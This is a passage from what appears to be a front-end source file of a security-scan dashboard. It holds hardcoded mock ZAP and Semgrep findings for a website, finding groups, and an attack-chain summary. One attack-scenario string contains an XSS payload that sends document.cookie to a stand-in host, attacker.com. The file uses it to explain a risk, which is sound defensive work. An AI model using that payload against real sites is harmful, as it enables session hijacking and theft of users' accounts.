        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.287Z"
        },
        "instances": [
            {
                "id": "57",
                "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "1831565813",
                "otherinfo": "1831565813, which evaluates to: 2028-01-15 16:16:53."
            },
            {
                "id": "58",
                "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "1879048192",
                "otherinfo": "1879048192, which evaluates to: 2029-07-18 05:49:52."
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e11"
        },
        "id": "f1a35c7a-f2b6-4f46-9810-2548130c8673",
        "scanner": "zap",
        "title": "Information Disclosure - Suspicious Comments",
        "description": "<p>The response appears to contain suspicious comments which may help an attacker.</p>",
        "english_title": "Information Disclosure via Suspicious Code Comments",
        "english_description": "The application's response contains comments that appear suspicious, specifically mentioning terms like \"select\" in a context that might indicate SQL queries or other sensitive logic. While comments are generally harmless, suspicious comments can inadvertently leak information about the application's internal workings, database structure, or developer intentions. This information could be exploited by an attacker during reconnaissance to formulate more effective attacks, such as SQL injection or logic flaws.",
        "severity": "MEDIUM",
        "rationale": "Suspicious comments in code may disclose sensitive information, aiding attacker reconnaissance.",
        "cwe": [
            "615"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "select",
                    "otherinfo": "The following pattern was used: \\bSELECT\\b and was detected in likely comment: \"//www.w3.org/2000/svg\";case\"math\":return\"http://www.w3.org/1998/Math/MathML\";default:return\"http://www.w3.org/1999/xhtml\"}}funct\", see evidence field for the suspicious comment/snippet."
                }
            ]
        },
        "solution": "<p>Remove all comments that return information that may help an attacker and fix any underlying problems they refer to.</p>",
        "references": [],
        "confidence": "LOW",
        "likelihood": "LOW",
        "scan_date": null,
        "stale": false,
        "impact": "LOW",
        "category": "Information Disclosure",
        "subcategory": [
            "Reconnaissance",
            "Code Exposure"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10027",
            "alertRef": "10027",
            "alert": "Information Disclosure - Suspicious Comments",
            "name": "Information Disclosure - Suspicious Comments",
            "riskcode": "0",
            "confidence": "1",
            "riskdesc": "Informational (Low)",
            "desc": "<p>The response appears to contain suspicious comments which may help an attacker.</p>",
            "instances": [
                {
                    "id": "55",
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "select",
                    "otherinfo": "The following pattern was used: \\bSELECT\\b and was detected in likely comment: \"//www.w3.org/2000/svg\";case\"math\":return\"http://www.w3.org/1998/Math/MathML\";default:return\"http://www.w3.org/1999/xhtml\"}}funct\", see evidence field for the suspicious comment/snippet."
                }
            ],
            "count": "1",
            "solution": "<p>Remove all comments that return information that may help an attacker and fix any underlying problems they refer to.</p>",
            "otherinfo": "<p>The following pattern was used: \\bSELECT\\b and was detected in likely comment: \"//www.w3.org/2000/svg\";case\"math\":return\"http://www.w3.org/1998/Math/MathML\";default:return\"http://www.w3.org/1999/xhtml\"}}funct\", see evidence field for the suspicious comment/snippet.</p>",
            "reference": "",
            "cweid": "615",
            "wascid": "13",
            "sourceid": "13"
        },
        "group_id": "group-4-other-issues",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.287Z"
        },
        "instances": [
            {
                "id": "55",
                "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "select",
                "otherinfo": "The following pattern was used: \\bSELECT\\b and was detected in likely comment: \"//www.w3.org/2000/svg\";case\"math\":return\"http://www.w3.org/1998/Math/MathML\";default:return\"http://www.w3.org/1999/xhtml\"}}funct\", see evidence field for the suspicious comment/snippet."
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e12"
        },
        "id": "7b454fad-2f27-461e-ae6d-dcea161bfdb9",
        "scanner": "zap",
        "title": "Modern Web Application",
        "description": "<p>The application appears to be a modern web application. If you need to explore it automatically then the Ajax Spider may well be more effective than the standard one.</p>",
        "english_title": "Application Identified as Modern Web Application",
        "english_description": "The scanner has identified the target as a modern web application, indicated by the presence of module scripts and a lack of traditional links. This finding is informational and suggests that a standard spidering approach might be less effective for comprehensive exploration. For better coverage, an Ajax Spider or similar dynamic analysis tool capable of interacting with client-side rendered content is recommended. This is not a security vulnerability but a note on scanning methodology.",
        "severity": "MEDIUM",
        "rationale": "Application is a modern web app, suggesting an Ajax Spider for better scanning coverage.",
        "cwe": [
            "-1"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                    "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                    "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                    "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
                }
            ]
        },
        "solution": "<p>This is an informational alert and so no changes are required.</p>",
        "references": [],
        "confidence": "MEDIUM",
        "likelihood": "VERY_LOW",
        "scan_date": null,
        "stale": false,
        "impact": "LOW",
        "category": "Observational",
        "subcategory": [
            "Scanning Methodology",
            "Application Type Detection"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10109",
            "alertRef": "10109",
            "alert": "Modern Web Application",
            "name": "Modern Web Application",
            "riskcode": "0",
            "confidence": "2",
            "riskdesc": "Informational (Medium)",
            "desc": "<p>The application appears to be a modern web application. If you need to explore it automatically then the Ajax Spider may well be more effective than the standard one.</p>",
            "instances": [
                {
                    "id": "6",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                    "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
                },
                {
                    "id": "43",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                    "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
                },
                {
                    "id": "21",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                    "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
                }
            ],
            "count": "3",
            "solution": "<p>This is an informational alert and so no changes are required.</p>",
            "otherinfo": "<p>No links have been found while there are scripts, which is an indication that this is a modern web application.</p>",
            "reference": "",
            "cweid": "-1",
            "wascid": "-1",
            "sourceid": "1"
        },
        "group_id": "group-4-other-issues",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.287Z"
        },
        "instances": [
            {
                "id": "6",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
            },
            {
                "id": "43",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
            },
            {
                "id": "21",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "<script type=\"module\" crossorigin src=\"/assets/index-CLp5wW0L.js\"></script>",
                "otherinfo": "No links have been found while there are scripts, which is an indication that this is a modern web application."
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e13"
        },
        "id": "b27280d0-49e1-4f7d-b496-d7a783436e74",
        "scanner": "zap",
        "title": "Retrieved from Cache",
        "description": "<p>The content was retrieved from a shared cache. If the response data is sensitive, personal or user-specific, this may result in sensitive information being leaked. In some cases, this may even result in a user gaining complete control of the session of another user, depending on the configuration of the caching components in use in their environment. This is primarily an issue where caching servers such as \"proxy\" caches are configured on the local network. This configuration is typically found in corporate or educational environments, for instance.</p>",
        "english_title": "Content Retrieved from Shared Cache",
        "english_description": "The application's content was retrieved from a shared cache, as indicated by the presence of the 'Age' HTTP header. If the cached response contains sensitive, personal, or user-specific information, this could lead to information leakage to unauthorized users. In certain scenarios, misconfigured caching could even enable session hijacking if session-critical data is cached. This issue is particularly relevant in environments utilizing proxy caches, such as corporate or educational networks.",
        "severity": "MEDIUM",
        "rationale": "Content retrieved from shared cache, risking sensitive data leakage if not properly controlled.",
        "cwe": [
            "525"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "uri": "https://sustainit.earth/sustainit.svg",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                }
            ]
        },
        "solution": "<p>Validate that the response does not contain sensitive, personal or user-specific information. If it does, consider the use of the following HTTP response headers, to limit, or prevent the content being stored and retrieved from the cache by another user:</p><p>Cache-Control: no-cache, no-store, must-revalidate, private</p><p>Pragma: no-cache</p><p>Expires: 0</p><p>This configuration directs both HTTP 1.0 and HTTP 1.1 compliant caching servers to not store the response, and to not retrieve the response (without validation) from the cache, in response to a similar request.</p>",
        "references": [
            "<p>https://tools.ietf.org/html/rfc7234</p><p>https://tools.ietf.org/html/rfc7231</p><p>https://www.rfc-editor.org/rfc/rfc9110.html</p>"
        ],
        "confidence": "MEDIUM",
        "likelihood": "MEDIUM",
        "scan_date": null,
        "stale": false,
        "impact": "MEDIUM",
        "category": "Security Misconfiguration",
        "subcategory": [
            "Caching Issues",
            "Information Disclosure",
            "Session Management"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10050",
            "alertRef": "10050-2",
            "alert": "Retrieved from Cache",
            "name": "Retrieved from Cache",
            "riskcode": "0",
            "confidence": "2",
            "riskdesc": "Informational (Medium)",
            "desc": "<p>The content was retrieved from a shared cache. If the response data is sensitive, personal or user-specific, this may result in sensitive information being leaked. In some cases, this may even result in a user gaining complete control of the session of another user, depending on the configuration of the caching components in use in their environment. This is primarily an issue where caching servers such as \"proxy\" caches are configured on the local network. This configuration is typically found in corporate or educational environments, for instance.</p>",
            "instances": [
                {
                    "id": "8",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "id": "52",
                    "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "id": "56",
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "id": "30",
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "id": "44",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "id": "22",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                },
                {
                    "id": "60",
                    "uri": "https://sustainit.earth/sustainit.svg",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "Age: 0",
                    "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
                }
            ],
            "count": "7",
            "solution": "<p>Validate that the response does not contain sensitive, personal or user-specific information. If it does, consider the use of the following HTTP response headers, to limit, or prevent the content being stored and retrieved from the cache by another user:</p><p>Cache-Control: no-cache, no-store, must-revalidate, private</p><p>Pragma: no-cache</p><p>Expires: 0</p><p>This configuration directs both HTTP 1.0 and HTTP 1.1 compliant caching servers to not store the response, and to not retrieve the response (without validation) from the cache, in response to a similar request.</p>",
            "otherinfo": "<p>The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use.</p>",
            "reference": "<p>https://tools.ietf.org/html/rfc7234</p><p>https://tools.ietf.org/html/rfc7231</p><p>https://www.rfc-editor.org/rfc/rfc9110.html</p>",
            "cweid": "525",
            "wascid": "-1",
            "sourceid": "1"
        },
        "group_id": "group-2-cache-management",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.287Z"
        },
        "instances": [
            {
                "id": "8",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "Age: 0",
                "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
            },
            {
                "id": "52",
                "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "Age: 0",
                "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
            },
            {
                "id": "56",
                "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "Age: 0",
                "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
            },
            {
                "id": "30",
                "uri": "https://sustainit.earth/favicon.ico",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "Age: 0",
                "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
            },
            {
                "id": "44",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "Age: 0",
                "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
            },
            {
                "id": "22",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "Age: 0",
                "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
            },
            {
                "id": "60",
                "uri": "https://sustainit.earth/sustainit.svg",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "Age: 0",
                "otherinfo": "The presence of the 'Age' header indicates that a HTTP/1.1 compliant caching server is in use."
            }
        ]
    }]

    const groups = [{
        "_id": {
            "$oid": "68f7e56bfe2116fec6627e14"
        },
        "group_id": "group-1-http-security-headers",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "group_title": "Missing and Misconfigured HTTP Security Headers",
        "group_description": "This group identifies multiple instances where critical HTTP security headers are either missing or improperly configured. These headers are essential for enhancing client-side security by mitigating common web vulnerabilities like Cross-Site Scripting (XSS), Clickjacking, and MIME-sniffing. The absence of these headers leaves the application vulnerable to various browser-based attacks and weakens its overall security posture.",
        "grouping_rationale": "",
        "finding_ids": [
            "707884eb-ff87-41a8-b02f-0af5f69a62c7",
            "8172e8e2-120b-46ca-a4e6-db48ccece7ce",
            "40ccec47-7c0f-4433-beaf-e43b2c530828",
            "794866a0-3355-4923-b250-d689127dca26",
            "9f6ec42a-5591-4309-8be6-ece49800c3d8"
        ],
        "total_findings": 5,
        "common_patterns": [
            "Lack of proactive security header implementation",
            "Reliance on default server configurations",
            "Missing browser-enforced security mechanisms",
            "Potential for client-side attacks (XSS, Clickjacking, MIME-sniffing)",
            "Incomplete defense-in-depth strategy"
        ],
        "severity_distribution": {
            "MEDIUM": 5
        },
        "scanner_distribution": {
            "zap": 5
        },
        "overall_severity": "MEDIUM",
        "remediation_priority": "HIGH",
        "estimated_effort": "Medium",
        "estimated_fixing_time": "1-2 days",
        "what_went_wrong": [
            "HTTP security headers are not consistently applied across the application.",
            "Default web server configurations are being used without security hardening.",
            "Critical browser-based security features like CSP and Permissions Policy are absent.",
            "The application is vulnerable to client-side attacks such as Clickjacking and MIME-sniffing.",
            "There is a lack of a comprehensive security header strategy for the web application."
        ],
        "what_went_right": [
            "The application is accessible over HTTPS, indicating basic transport security.",
            "The use of ZAP scanner helps identify missing security headers.",
            "The application is functional despite missing these headers.",
            "The issues are easily remediated by server configuration changes.",
            "The application appears to be a modern web application, suggesting a newer tech stack."
        ],
        "created_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        },
        "updated_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56bfe2116fec6627e15"
        },
        "group_id": "group-2-cache-management",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "group_title": "Cache Management and Information Exposure",
        "group_description": "This group highlights issues related to improper cache control and the potential for sensitive information to be exposed through caching mechanisms. Misconfigured cache directives can lead to unintended storage of private data in shared caches, increasing the risk of information leakage and unauthorized access to user-specific content.",
        "grouping_rationale": "",
        "finding_ids": [
            "6c5a91cc-78fc-49ea-ab94-da78c9eb57d4",
            "42b9f70c-03cd-489f-b62e-b14b19686cdf",
            "b27280d0-49e1-4f7d-b496-d7a783436e74"
        ],
        "total_findings": 3,
        "common_patterns": [
            "Improper `Cache-Control` header directives",
            "Potential exposure of sensitive data through caching",
            "Lack of clear policy for caching dynamic vs. static content",
            "Reliance on default caching behaviors",
            "Risk of information leakage from shared caches"
        ],
        "severity_distribution": {
            "MEDIUM": 3
        },
        "scanner_distribution": {
            "zap": 3
        },
        "overall_severity": "MEDIUM",
        "remediation_priority": "MEDIUM",
        "estimated_effort": "Medium",
        "estimated_fixing_time": "1 day",
        "what_went_wrong": [
            "The `Cache-Control` header is not properly configured for sensitive content.",
            "Sensitive or user-specific information might be stored in shared caches.",
            "There is no explicit strategy to prevent caching of dynamic or private data.",
            "The application relies on default caching mechanisms that may not be secure.",
            "Potential for information disclosure through cached responses."
        ],
        "what_went_right": [
            "The application is functional and serves content efficiently.",
            "The ZAP scanner successfully identified caching-related issues.",
            "The issues are well-documented with clear remediation steps.",
            "The application is likely using a standard web server with caching capabilities.",
            "The identified issues are not immediately exploitable for critical impact."
        ],
        "created_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        },
        "updated_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56bfe2116fec6627e16"
        },
        "group_id": "group-3-express-session-config",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "group_title": "Insecure Express.js Session Cookie Configuration",
        "group_description": "This group focuses on multiple misconfigurations within the Express.js session middleware, specifically concerning session cookies. The absence of critical security flags and attributes, such as HttpOnly, Secure, Domain, Path, and Expires, significantly weakens session management. These vulnerabilities increase the risk of session hijacking, cookie manipulation, and unauthorized access to user sessions, highlighting a fundamental flaw in the application's authentication and session handling.",
        "grouping_rationale": "",
        "finding_ids": [
            "123bcae3-f800-4554-afda-01d0e84780e9",
            "e22b5f57-6009-415b-b384-ec0e7d5634f0",
            "1a7b38b9-1237-413e-9186-56d10444a8d4",
            "a0688a9f-4e58-4285-ba04-862271b0a203",
            "a413d2d9-adde-49e0-932d-0ca8a07f3c9d",
            "29798afd-bbd3-4dd5-964a-b6e97e8cd171"
        ],
        "total_findings": 6,
        "common_patterns": [
            "Default or insecure session cookie settings in Express.js",
            "Lack of critical cookie attributes (`HttpOnly`, `Secure`, `Domain`, `Path`, `Expires`)",
            "Potential for session hijacking and cookie manipulation",
            "Weaknesses in authentication and session management",
            "Incomplete understanding of secure cookie practices",
            "Disclosure of session cookie name"
        ],
        "severity_distribution": {
            "MEDIUM": 4,
            "HIGH": 2
        },
        "scanner_distribution": {
            "semgrep": 6
        },
        "overall_severity": "MEDIUM",
        "remediation_priority": "CRITICAL",
        "estimated_effort": "Medium",
        "estimated_fixing_time": "2-3 days",
        "what_went_wrong": [
            "Session cookies are not configured with the `HttpOnly` flag, making them vulnerable to XSS.",
            "The `Secure` flag is missing, allowing session cookies to be sent over unencrypted HTTP.",
            "Default session cookie names are used, potentially aiding attackers in reconnaissance.",
            "Essential cookie attributes like `Domain`, `Path`, and `Expires` are not explicitly set.",
            "The application's session management lacks robust security configurations, increasing risk."
        ],
        "what_went_right": [
            "The application uses a session management mechanism, which is a good starting point.",
            "Semgrep successfully identified multiple related misconfigurations in the codebase.",
            "The issues are localized to the Express.js session middleware configuration.",
            "Remediation involves modifying configuration parameters rather than complex code rewrites.",
            "The application is built on Express.js, a widely used framework with known security best practices."
        ],
        "created_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        },
        "updated_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56bfe2116fec6627e17"
        },
        "group_id": "group-4-other-issues",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "group_title": "Miscellaneous Security and Informational Findings",
        "group_description": "This group encompasses a diverse set of security findings that do not fit into the other categories, along with informational alerts. It includes critical issues like running containers as root, high-severity client-side integrity concerns, and various information disclosure vulnerabilities. This group highlights a range of security weaknesses across different layers of the application and its deployment, requiring varied remediation approaches.",
        "grouping_rationale": "",
        "finding_ids": [
            "d4771b89-6dc6-4a6c-8aa5-b4d2a2f57ae3",
            "5c9530fc-b2ce-4017-9359-9565dd79ff5a",
            "49693309-edfd-44d8-9fc6-594787a0f558",
            "f1a35c7a-f2b6-4f46-9810-2548130c8673",
            "7b454fad-2f27-461e-ae6d-dcea161bfdb9"
        ],
        "total_findings": 5,
        "common_patterns": [
            "Diverse security misconfigurations across different layers (container, client-side, information disclosure)",
            "Lack of adherence to security best practices in specific areas",
            "Informational findings requiring manual review or indicating specific application characteristics",
            "Potential for privilege escalation or supply chain attacks",
            "Unnecessary information exposure"
        ],
        "severity_distribution": {
            "CRITICAL": 1,
            "HIGH": 1,
            "LOW": 1,
            "MEDIUM": 2
        },
        "scanner_distribution": {
            "semgrep": 1,
            "zap": 4
        },
        "overall_severity": "MEDIUM",
        "remediation_priority": "HIGH",
        "estimated_effort": "High",
        "estimated_fixing_time": "2-3 weeks",
        "what_went_wrong": [
            "The Dockerfile allows processes to run as root, posing a critical privilege escalation risk.",
            "External resources are loaded without Subresource Integrity, opening a supply chain attack vector.",
            "Unix timestamps are disclosed, potentially aiding attackers in timing attacks or reconnaissance.",
            "Suspicious comments in the code may reveal sensitive information or internal logic.",
            "There is no consistent approach to securing all aspects of the application and its deployment."
        ],
        "what_went_right": [
            "The application is being scanned by multiple security tools (Semgrep, ZAP).",
            "The application is identified as a modern web application, suggesting a contemporary architecture.",
            "Some findings are informational, indicating areas for review rather than immediate vulnerabilities.",
            "The presence of a Dockerfile indicates containerization, which can improve deployment consistency.",
            "The application is functional despite these diverse security findings."
        ],
        "created_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        },
        "updated_at": {
            "$date": "2025-10-22T01:26:27.866Z"
        }
    }]

    const dependencyChains = [
        {
            "_id": {
                "$oid": "68f7e56cfe2116fec6627e19"
            },
            "chain_id": "cross-tool-chain-1",
            "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
            "chain_title": "XSS via Missing CSP Enabling Session Hijacking with Non-HttpOnly Cookie",
            "chain_description": "",
            "finding_ids": [
                "707884eb-ff87-41a8-b02f-0af5f69a62c7",
                "a0688a9f-4e58-4285-ba04-862271b0a203"
            ],
            "relationship_ids": [
                "1ecdb5d3-c5b1-4bc1-bce5-d3fd28fc58f8"
            ],
            "critical_path": [
                "707884eb-ff87-41a8-b02f-0af5f69a62c7",
                "a0688a9f-4e58-4285-ba04-862271b0a203"
            ],
            "remediation_priority": "CRITICAL",
            "estimated_effort": null,
            "complexity_score": 0.2,
            "potential_impact": "CRITICAL - Session hijacking, unauthorized access, data exfiltration, impersonation, and potential further compromise of the application and user data.",
            "attack_scenarios": [
                "Scenario 1: Malicious Link/Input Injection: An attacker crafts a malicious link containing an XSS payload (e.g., `<script>document.location='http://attacker.com/log?c='+document.cookie</script>`). Due to the missing CSP (ZAP finding), the browser does not block this script. When an unsuspecting user clicks the link or views content containing the injected script, the script executes. Because the Express.js session cookie lacks the `HttpOnly` flag (SEMGREP finding), the script can access `document.cookie` and send the session cookie to the attacker's server. The attacker then uses this stolen cookie to hijack the user's session, gaining unauthorized access to their account.",
                "Scenario 2: Stored XSS in User-Generated Content: An attacker identifies a part of the application where user-generated content is displayed without proper sanitization (e.g., a comment section or profile description). They inject a persistent XSS payload. The missing CSP (ZAP finding) fails to prevent the execution of this stored script. When other users view the compromised content, the script executes in their browsers. The script then exploits the `HttpOnly`-less Express.js session cookie (SEMGREP finding) to steal their session tokens, allowing the attacker to impersonate multiple users and access their data."
            ],
            "created_at": {
                "$date": "2025-10-22T01:26:28.377Z"
            },
            "updated_at": {
                "$date": "2025-10-22T01:26:28.377Z"
            }
        }
    ]

    const dependencyRelationships = [
        {
            "_id": {
                "$oid": "68f7e56cfe2116fec6627e18"
            },
            "relationship_id": "606ef815-2d9a-48fa-afde-4dc5078a5920",
            "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
            "source_finding_id": "707884eb-ff87-41a8-b02f-0af5f69a62c7",
            "target_finding_id": "a0688a9f-4e58-4285-ba04-862271b0a203",
            "relationship_type": "enables",
            "strength": 0.9,
            "description": "The absence of a Content Security Policy (CSP) header (ZAP) significantly increases the risk of Cross-Site Scripting (XSS) attacks. If an XSS vulnerability is successfully exploited, the lack of the `HttpOnly` flag on the Express.js session cookie (SEMGREP) allows the malicious script to access and steal the session cookie, leading to session hijacking. Thus, the missing CSP enables a more effective exploitation of the insecure cookie configuration.",
            "evidence": [
                "ZAP finding: Content Security Policy (CSP) Header Not Set (ID: 707884eb-ff87-41a8-b02f-0af5f69a62c7) indicates no client-side protection against XSS.",
                "SEMGREP finding: express-cookie-session-no-httponly (ID: a0688a9f-4e58-4285-ba04-862271b0a203) indicates the session cookie is accessible via client-side scripts.",
                "Common attack vector: XSS combined with non-HttpOnly cookies for session hijacking."
            ],
            "source_tool": "zap",
            "target_tool": "semgrep",
            "created_at": {
                "$date": "2025-10-22T01:26:28.314Z"
            }
        }
    ]

    const getSeverityColor = (severity: string) => {
        switch (severity) {
            case 'CRITICAL':
                return 'bg-red-100 dark:bg-red-900/30 text-red-700 dark:text-red-300 border-red-200 dark:border-red-700'
            case 'HIGH':
